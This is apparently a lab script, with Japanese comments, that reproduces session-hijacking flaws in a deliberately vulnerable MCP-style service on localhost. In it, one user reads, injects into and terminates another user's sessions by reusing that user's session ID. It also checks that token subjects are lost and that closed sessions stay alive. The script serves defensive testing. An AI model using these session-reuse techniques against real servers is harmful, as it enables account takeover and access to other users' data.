#!/usr/bin/env bash
# 修正前（脆弱な構成）で、4つの観点の欠陥が実際に起きることを確かめる（127.0.0.1 の演習環境専用）。
# セッション ID は、正規の利用者（alice）が受け取った値を使う（別の経路で知った、という前提の再現）。
# ID の推測・総当たりはしない。データはすべて架空。
set -euo pipefail

cd "$(dirname "$0")/.."

if ! command -v python3 >/dev/null 2>&1; then
  echo "ERROR: required command not found: python3" >&2
  exit 1
fi

python3 - <<'PY'
import os
import sys
import time
import uuid

sys.path.insert(0, os.path.join(os.getcwd(), "scripts"))
from lab_client import (LabError, SseSession, bearer, introspect, login, memos_of, refresh, rpc,
                        sh_delete, sh_initialize, sh_tool, sse_call, sse_post, tool, tool_result,
                        unknown_session_id, wait_ready)


def fail(msg):
    sys.exit(f"FAIL: {msg}")


try:
    print("=== [0] Waiting for service readiness ===")
    wait_ready()
    print("  ready")
    alice = login("alice")              # 共有クライアント経由の alice（セッションの作成者）
    bob = login("bob")                  # 同じ共有クライアント経由の bob（別の利用者）
    bob_cli = login("bob", "cli")       # 別のクライアント経由の bob
    guest = login("guest")              # 別の発行者で、alice と同じ sub の値を持つ検証用アカウント
    marker = f"架空の見積もりメモ-{uuid.uuid4().hex[:12]}"

    print("=== [1] Layer 1 & 2 (Streamable HTTP): another principal uses alice's session ID ===")
    r, sid = sh_initialize(alice.token)
    if sid is None:
        fail(f"alice could not open a Streamable HTTP session: {r}")
    r = sh_tool(alice.token, sid, "memo_save", {"text": marker})
    if tool_result(r) is None:
        fail(f"alice could not save a memo in her own session: {r}")
    for label, who in (
        ("bob via another client (lab-cli-client)", bob_cli),
        ("bob via the same shared client", bob),
        ("guest of another issuer with the same subject value", guest),
    ):
        r = sh_tool(who.token, sid, "memo_list")
        if r.status != 200 or marker not in memos_of(tool_result(r)):
            fail(f"expected {label} to read alice's memo through her session, got {r}")
        print(f"REPRODUCED: {label} read alice's memo with her session ID (HTTP {r.status}; the result came back to the sender)")

    r, sid2 = sh_initialize(alice.token)
    if sid2 is None:
        fail(f"alice could not open a second session: {r}")
    r = sh_delete(bearer(bob.token), sid2)
    if r.status != 200:
        fail(f"expected bob to terminate alice's session, got {r}")
    r = sh_tool(alice.token, sid2, "memo_list")
    if r.status != 404:
        fail(f"expected alice's terminated session to be gone, got {r}")
    print("REPRODUCED: bob terminated alice's session with DELETE (alice now gets 404 on it)")

    print("=== [2] Layer 1 & 2 (SSE): a message from another principal is processed in alice's session ===")
    stream = SseSession(bearer(alice.token))
    if stream.status != 200 or not stream.session_id:
        fail(f"alice could not open an SSE stream (HTTP {stream.status})")
    injected = f"差し込まれたメモ-{uuid.uuid4().hex[:12]}"
    r = sse_post(bearer(bob.token), stream.session_id, tool("memo_save", {"text": injected}, "inject-1"))
    if r.status != 202:
        fail(f"expected bob's message to be accepted on alice's SSE session, got {r}")
    if stream.wait_reply("inject-1") is None:
        fail("expected the reply to bob's message to appear on alice's stream")
    print("REPRODUCED: bob's message was accepted (HTTP 202) and its reply was delivered to alice's event stream")
    r, reply = sse_call(stream, alice.token, tool("memo_list", msg_id="alice-list-1"))
    if reply is None or injected not in memos_of(reply.get("result")):
        fail(f"expected bob's injected memo to be in alice's session, got {r} {reply}")
    print("REPRODUCED: alice's own memo list now contains the memo injected by bob")
    for label, who in (("bob via another client", bob_cli), ("guest of another issuer", guest)):
        r = sse_post(bearer(who.token), stream.session_id, rpc("ping", msg_id=f"ping-{who.account}-{who.client}"))
        if r.status != 202:
            fail(f"expected {label} to be accepted on alice's SSE session, got {r}")
    print("REPRODUCED: messages from bob via another client and from guest were also accepted (HTTP 202)")

    print("=== [3] Layer 2: the token verifier drops subject and issuer ===")
    info = introspect(alice.token)
    if not info.get("sub") or not info.get("iss"):
        fail(f"expected the authorization server to report sub and iss for alice's token, got keys {sorted(info)}")
    r = sh_tool(alice.token, sid, "whoami")
    view = (tool_result(r) or {}).get("principal")
    if not isinstance(view, dict) or view.get("subject") is not None or view.get("issuer") is not None:
        fail(f"expected the server to see only client_id for alice (subject/issuer None), got {view}")
    print(f"REPRODUCED: introspection reports sub and iss, but the server sees {view} (only client_id remains)")

    print("=== [4] Layer 3: a refreshed token loses the subject ===")
    alice2 = refresh(alice)
    info2 = introspect(alice2.token)
    if not info2.get("active") or "sub" in info2:
        fail(f"expected alice's refreshed token to be active without sub, got keys {sorted(info2)}")
    print("REPRODUCED: original token has sub, the refreshed token has no sub (the subject is not carried through refresh)")

    print("=== [5] Layer 4: a closed SSE session keeps answering, unlike an unknown session ===")
    closed_sid = stream.session_id
    stream.close()
    time.sleep(2.5)
    r_closed = sse_post(bearer(alice.token), closed_sid, rpc("ping", msg_id="after-close"))
    r_unknown = sse_post(bearer(alice.token), unknown_session_id(), rpc("ping", msg_id="unknown"))
    if r_unknown.status != 404:
        fail(f"expected an unknown session to be 404, got {r_unknown}")
    if r_closed.status != 202:
        fail(f"expected the closed SSE session to be still accepted, got {r_closed}")
    print(f"REPRODUCED: after alice closed her stream, the old session ID still answers HTTP {r_closed.status}; an unknown ID answers HTTP {r_unknown.status}")
    print("  (also in [1]/[2], another principal got HTTP 200/202 instead of the unknown-session 404)")
except LabError as e:
    sys.exit(f"ERROR: {e}")

print("ALL VULNERABILITY REPRODUCTION CHECKS PASSED")
PY
